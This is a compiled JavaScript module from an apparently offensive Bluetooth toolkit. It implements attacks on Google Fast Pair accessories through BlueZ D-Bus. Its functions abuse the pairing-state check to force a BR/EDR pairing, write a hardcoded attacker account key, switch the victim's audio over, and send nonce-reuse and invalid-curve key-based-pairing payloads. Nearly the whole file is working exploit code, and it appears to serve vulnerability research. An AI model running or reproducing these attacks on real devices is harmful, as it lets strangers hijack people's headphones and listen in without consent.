"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
exports.FastPairService = void 0;
const parser_1 = require("./message-stream/parser");
const session_1 = require("./message-stream/session");
const bluetoothctl_1 = require("./bluetoothctl");
const model_id_resolver_1 = require("./model-id-resolver");
const dbus_next_1 = require("dbus-next");
const constants_1 = __importDefault(require("./constants"));
const protocol_1 = __importDefault(require("./protocol"));
const utils_1 = __importDefault(require("./utils"));
/** A hardcoded account key for performing the attacks. */
const ACCOUNT_KEY = Buffer.concat([
    Buffer.from([0x04]),
    Buffer.from("370beacd6f09e6f70dfe7fc5ad20a9", "hex"),
]);
/**
 * An abstract Fast Pair service that can perform attacks against vulnerable devices.
 */
class AbstractFastPairService {
    manager;
    device;
    constructor(manager, device) {
        this.manager = manager;
        this.device = device;
    }
    /**
     * Tests whether the pairing state predicate is correctly enforced.
     * @param options Attack options.
     * @param log A function that can be used to indicate the progress of the attack.
     */
    async testPairingStatePredicate(options, log, signal) {
        if (!this.device.modelId)
            throw new Error("Target device does not have a Model ID.");
        log("Getting device data from Google");
        const data = await (0, model_id_resolver_1.getDeviceInfo)(this.device.modelId.value);
        signal.throwIfAborted();
        const { cipher, decipher, payload } = protocol_1.default.generateKeyBasedPairingMessage(this.device.address, Buffer.from(data.publicKey, "hex"));
        return await new Promise((resolve, reject) => {
            /** Handler when a notification is received */
            const onNotify = async (buffer) => {
                log("🔥 Received response");
                if (!options.bond)
                    return resolve();
                const result = decipher.update(buffer);
                const address = result.subarray(1, 7).toString("hex").toUpperCase();
                const addr = `${address.substring(0, 2)}:${address.substring(2, 4)}:${address.substring(4, 6)}:${address.substring(6, 8)}:${address.substring(8, 10)}:${address.substring(10, 12)}`;
                if (signal.aborted)
                    return reject(signal.reason);
                log("Starting bluetoothctl session");
                const session = new bluetoothctl_1.BluetoothCtlSession();
                try {
                    log("Pinging device");
                    try {
                        await utils_1.default.exec(`l2ping -c 1 ${addr}`);
                    }
                    catch {
                        log("l2ping failed or is not available, waiting 2s...");
                        await new Promise((resolve) => setTimeout(resolve, 2000));
                    }
                    if (signal.aborted)
                        return reject(signal.reason);
                    let passkey = 0;
                    try {
                        log("Starting BR/EDR pairing");
                        passkey = await session.pair(addr, signal);
                    }
                    catch (e) {
                        if (e instanceof Error && e.message == "org.bluez.Error.AlreadyExists") {
                            return reject(new Error("Target device is already paired."));
                        }
                        else {
                            return reject(new Error(e instanceof Error ? e.message : typeof e == "string" ? e : "Failed to pair."));
                        }
                    }
                    log(`Passkey is ${passkey}`);
                    const message = await protocol_1.default.generatePasskeyMessage(cipher, passkey);
                    if (signal.aborted)
                        return reject(signal.reason);
                    log("Writing BR/EDR passkey to characteristic");
                    await this.writePasskey(message);
                    if (signal.aborted)
                        return reject(signal.reason);
                    log("Confirming pairing");
                    await session.confirm(signal);
                    const [_, data] = await this.manager.waitForDevice(addr, signal);
                    const d = data["org.bluez.Device1"];
                    const paired = d.Paired?.value;
                    if (!paired) {
                        return reject(new Error("not paired here?"));
                    }
                    if (signal.aborted)
                        return reject(signal.reason);
                    // write account key if requested
                    if (options.writeAccountKey) {
                        log("Writing account key...");
                        try {
                            await this.writeAccountKey(cipher.update(ACCOUNT_KEY));
                        }
                        catch (e) {
                            if (typeof e == "object" && e && "text" in e && typeof e.text === "string") {
                                if (e.text.endsWith("0x81")) {
                                    log(`❌ Error: ${e.text}`);
                                    throw new Error("Failed to write account key, provider likely requires bonding");
                                }
                            }
                            throw new Error("Unknown error.");
                        }
                        log("✅ Account key written");
                    }
                    if (signal.aborted)
                        return reject(signal.reason);
                    // switch back to previous device if requested
                    if (options.switchBack) {
                        log("Opening RFCOMM connection...");
                        const session = await session_1.MessageStreamSession.open(addr, ACCOUNT_KEY);
                        try {
                            log("Waiting for Audio Switch initialization...");
                            const hasAudioSwitch = await session.waitForAudioSwitch(signal);
                            if (hasAudioSwitch) {
                                log("Device supports Audio Switch, waiting 1.5s...");
                                await new Promise((resolve) => setTimeout(resolve, 1500));
                                session.send(new parser_1.SwitchBackAudioSwitchMessage());
                                log("✅ Sent Audio Switch back message");
                            }
                            else {
                                throw new Error("Device does not support Audio Switch.");
                            }
                        }
                        finally {
                            session.close();
                        }
                    }
                    resolve();
                }
                catch (e) {
                    reject(e);
                }
                finally {
                    session.close();
                }
            };
            log("Registering notification handler");
            this.onKeyBasedPairingNotify(onNotify)
                .then((cleanup) => {
                if (signal.aborted) {
                    cleanup();
                }
                else {
                    signal.addEventListener("abort", () => {
                        cleanup();
                        reject(signal.reason);
                    });
                }
                if (signal.aborted)
                    reject(signal.reason);
                log("Writing to key based pairing characteristic");
                return this.writeKeyBasedPairing(payload);
            })
                .then(() => {
                if (signal.aborted)
                    reject(signal.reason);
                log("Written, waiting for notification");
            })
                .catch((e) => reject(e));
        });
    }
    /**
     * Tests whether devices correctly reject requests with reused nonces.
     * @param log A function that can be used to indicate the progress of the attack.
     */
    async testNonceReuse(log = () => { }, signal) {
        if (!this.device.modelId)
            throw new Error("Target device does not have a Model ID.");
        log("Getting device data from Google");
        const data = await (0, model_id_resolver_1.getDeviceInfo)(this.device.modelId.value);
        signal.throwIfAborted();
        log("Getting payload...");
        const { payload, decipher } = protocol_1.default.generateKeyBasedPairingMessage(this.device.address, Buffer.from(data.publicKey, "hex"));
        log("Starting notifications...");
        let clearListener = undefined;
        const createResponsePromise = () => {
            return new Promise((resolve, reject) => {
                const onValueChanged = async (value) => {
                    const result = decipher.update(value);
                    const address = result.subarray(1, 7).toString("hex").toUpperCase();
                    const addr = `${address.substring(0, 2)}:${address.substring(2, 4)}:${address.substring(4, 6)}:${address.substring(6, 8)}:${address.substring(8, 10)}:${address.substring(10, 12)}`;
                    log(`🔥 Received response: ${addr}`);
                };
                const handler = (value) => {
                    onValueChanged(value).then(resolve).catch(reject);
                };
                this.onKeyBasedPairingNotify(handler).then((result) => (clearListener = result));
            });
        };
        let promise = createResponsePromise();
        log("Writing payload (1/3)...");
        await utils_1.default.awaitWithTimeout(this.writeKeyBasedPairing(payload), 5000);
        await utils_1.default.awaitWithTimeout(promise, 10000);
        signal.throwIfAborted();
        promise = createResponsePromise();
        log("Writing payload (2/3)...");
        try {
            await utils_1.default.awaitWithTimeout(this.writeKeyBasedPairing(payload), 5000);
            await utils_1.default.awaitWithTimeout(promise, 10000);
        }
        catch {
            log("⚠️ Failed to write second payload");
            if (clearListener)
                clearListener();
        }
        signal.throwIfAborted();
        log("Disconnecting and reconnecting for final payload...");
        await this.device.disconnect();
        signal.throwIfAborted();
        await this.device.connect(signal);
        signal.throwIfAborted();
        promise = createResponsePromise();
        log("Writing payload (3/3)...");
        try {
            await utils_1.default.awaitWithTimeout(this.writeKeyBasedPairing(payload), 5000);
            await utils_1.default.awaitWithTimeout(promise, 10000);
        }
        catch (e) {
            log("⚠️ Failed to write final payload");
            if (clearListener)
                clearListener();
        }
        return "success";
    }
    /**
     * Tests whether devices correctly ignore or reject requests that use a public key on the wrong curve.
     * @param log A function that can be used to indicate the progress of the attack.
     */
    async testInvalidCurve(log = () => { }, signal) {
        if (!this.device.modelId)
            throw new Error("Target device does not have a Model ID.");
        const possiblePayloads = protocol_1.default.generatePossibleInvalidKeyBasedPairingMessages(this.device.address);
        const successfulPayloads = [];
        for (let i = 0; i < possiblePayloads.length; i++) {
            log(`Trying payload ${i + 1}/${possiblePayloads.length}`);
            const { payload } = possiblePayloads[i];
            if (!this.device.connected) {
                log("Device has disconnected, reconnecting...");
                try {
                    await this.device.connect();
                    log("Reconnected to the device");
                }
                catch {
                    throw new Error("Failed to reconnect to the device");
                }
            }
            try {
                const [cleanup, resultPromise] = await new Promise((resolve, reject) => {
                    const promise = new Promise((resolveInner) => {
                        this.onKeyBasedPairingNotify(() => resolveInner())
                            .then((cleanup) => {
                            resolve([cleanup, promise]);
                        })
                            .catch(reject);
                    });
                });
                try {
                    await this.writeKeyBasedPairing(payload);
                    try {
                        await Promise.race([
                            resultPromise,
                            new Promise((_, reject) => setTimeout(reject, 5000)),
                        ]);
                        successfulPayloads.push(i);
                    }
                    catch {
                        log("⚠️ Operation timed out");
                    }
                }
                catch (e) {
                    if (e instanceof dbus_next_1.DBusError &&
                        (e.text == "Operation failed with ATT error: 0x0e" ||
                            e.text == "Operation failed with ATT error: 0x81")) {
                        log("⚠️ Operation failed (write rejected)");
                    }
                    else if (e instanceof dbus_next_1.DBusError && e.text == "Not connected") {
                        log(`⚠️ Operation failed because the device was not connected, retrying...`);
                        i--;
                        break;
                    }
                    else {
                        log(`‼️ Operation failed: ${e}`);
                    }
                }
                finally {
                    cleanup();
                }
            }
            catch (e) {
                log("⚠️ Operation failed");
            }
            finally {
                signal.throwIfAborted();
            }
        }
        if (successfulPayloads.length > 0) {
            log(`✅ ${successfulPayloads.length}/${possiblePayloads.length} accepted`);
        }
        else {
            log(`No payloads were accepted`);
            throw new Error("No payloads were accepted");
        }
    }
}
/**
 * Implementation of the Fast Pair service for Linux hosts.
 */
class LinuxFastPairService extends AbstractFastPairService {
    modelIdProxy;
    keyBasedPairingProxy;
    passkeyProxy;
    accountKeyProxy;
    constructor(modelIdProxy, keyBasedPairingProxy, passkeyProxy, accountKeyProxy, device, manager) {
        super(manager, device);
        this.modelIdProxy = modelIdProxy;
        this.keyBasedPairingProxy = keyBasedPairingProxy;
        this.passkeyProxy = passkeyProxy;
        this.accountKeyProxy = accountKeyProxy;
    }
    /**
     * Creates a new Fast Pair service from the service's D-Bus path.
     * @param path The service's D-Bus path.
     * @param objectManager The object manager of the device.
     * @param bus The main message bus.
     * @param device The device.
     * @param manager The device manager.
     * @returns
     */
    static async fromPath(path, objectManager, bus, device, manager) {
        const objects = await objectManager.GetManagedObjects();
        const characteristics = Object.entries(objects).filter(([p, _]) => {
            if (!p.startsWith(path))
                return false;
            const parts = p.substring(path.length + 1).split("/");
            return parts.length === 1 && parts[0] !== "";
        });
        let modelIdProxy = undefined;
        let keyBasedPairingProxy = undefined;
        let passkeyProxy = undefined;
        let accountKeyProxy = undefined;
        for (const [path, data] of characteristics) {
            const gattService = data["org.bluez.GattCharacteristic1"];
            const uuid = gattService.UUID.value;
            if (uuid === constants_1.default.FAST_PAIR_MODEL_ID_UUID)
                modelIdProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.DEPRECATED_FAST_PAIR_MODEL_ID_UUID)
                modelIdProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.FAST_PAIR_KEY_BASED_PAIRING_UUID)
                keyBasedPairingProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.DEPRECATED_FAST_PAIR_KEY_BASED_PAIRING_UUID)
                keyBasedPairingProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.FAST_PAIR_PASSKEY_UUID)
                passkeyProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.DEPRECATED_FAST_PAIR_PASSKEY_UUID)
                passkeyProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.FAST_PAIR_ACCOUNT_KEY_UUID)
                accountKeyProxy = await bus.getProxyObject("org.bluez", path);
            if (uuid === constants_1.default.DEPRECATED_FAST_PAIR_ACCOUNT_KEY_UUID)
                accountKeyProxy = await bus.getProxyObject("org.bluez", path);
        }
        return new this(modelIdProxy, keyBasedPairingProxy, passkeyProxy, accountKeyProxy, device, manager);
    }
    /**
     * Reads the model ID from its characteristic.
     * @returns The model ID.
     */
    async readModelIdCharacteristic() {
        if (!this.modelIdProxy)
            throw new Error("No model ID characteristic available");
        const characteristic = this.modelIdProxy.getInterface("org.bluez.GattCharacteristic1");
        const result = await characteristic.ReadValue({});
        const value = result.readUIntBE(0, 3);
        return value;
    }
    /**
     * Registers a callback function that is called when the key based pairing characteristic is notified.
     * The handler is automatically cleaned up after the notification is processed.
     * @param cb The callback function.
     * @returns A cleanup function that cleans up the handler before a notification is processed.
     */
    async onKeyBasedPairingNotify(cb) {
        const characteristic = this.keyBasedPairingProxy.getInterface("org.bluez.GattCharacteristic1");
        const properties = this.keyBasedPairingProxy.getInterface("org.freedesktop.DBus.Properties");
        function onPropertiesChanged(iface, changed, invalidated) {
            const value = changed.Value?.value;
            if (value) {
                properties.off("PropertiesChanged", onPropertiesChanged);
                cb(value);
            }
        }
        properties.on("PropertiesChanged", onPropertiesChanged);
        // start notifications
        try {
            await characteristic.StartNotify();
        }
        catch (e) {
            if (!(e instanceof dbus_next_1.DBusError) || e.type != "org.bluez.Error.InProgress")
                throw e;
        }
        return () => properties.off("PropertiesChanged", onPropertiesChanged);
    }
    /**
     * Writes a message to the key based pairing characteristic.
     * @param data The message payload.
     */
    async writeKeyBasedPairing(data) {
        const characteristic = this.keyBasedPairingProxy.getInterface("org.bluez.GattCharacteristic1");
        await characteristic.WriteValue(data, {});
    }
    /**
     * Writes a message to the passkey characteristic.
     * @param data The message payload.
     */
    async writePasskey(data) {
        const characteristic = this.passkeyProxy.getInterface("org.bluez.GattCharacteristic1");
        await characteristic.WriteValue(data, {});
    }
    /**
     * Writes a message to the account key characteristic.
     * @param data The message payload.
     */
    async writeAccountKey(data) {
        const characteristic = this.accountKeyProxy.getInterface("org.bluez.GattCharacteristic1");
        await characteristic.WriteValue(data, {});
    }
}
exports.FastPairService = LinuxFastPairService;
exports.default = LinuxFastPairService;
//# sourceMappingURL=fast-pair-service.js.map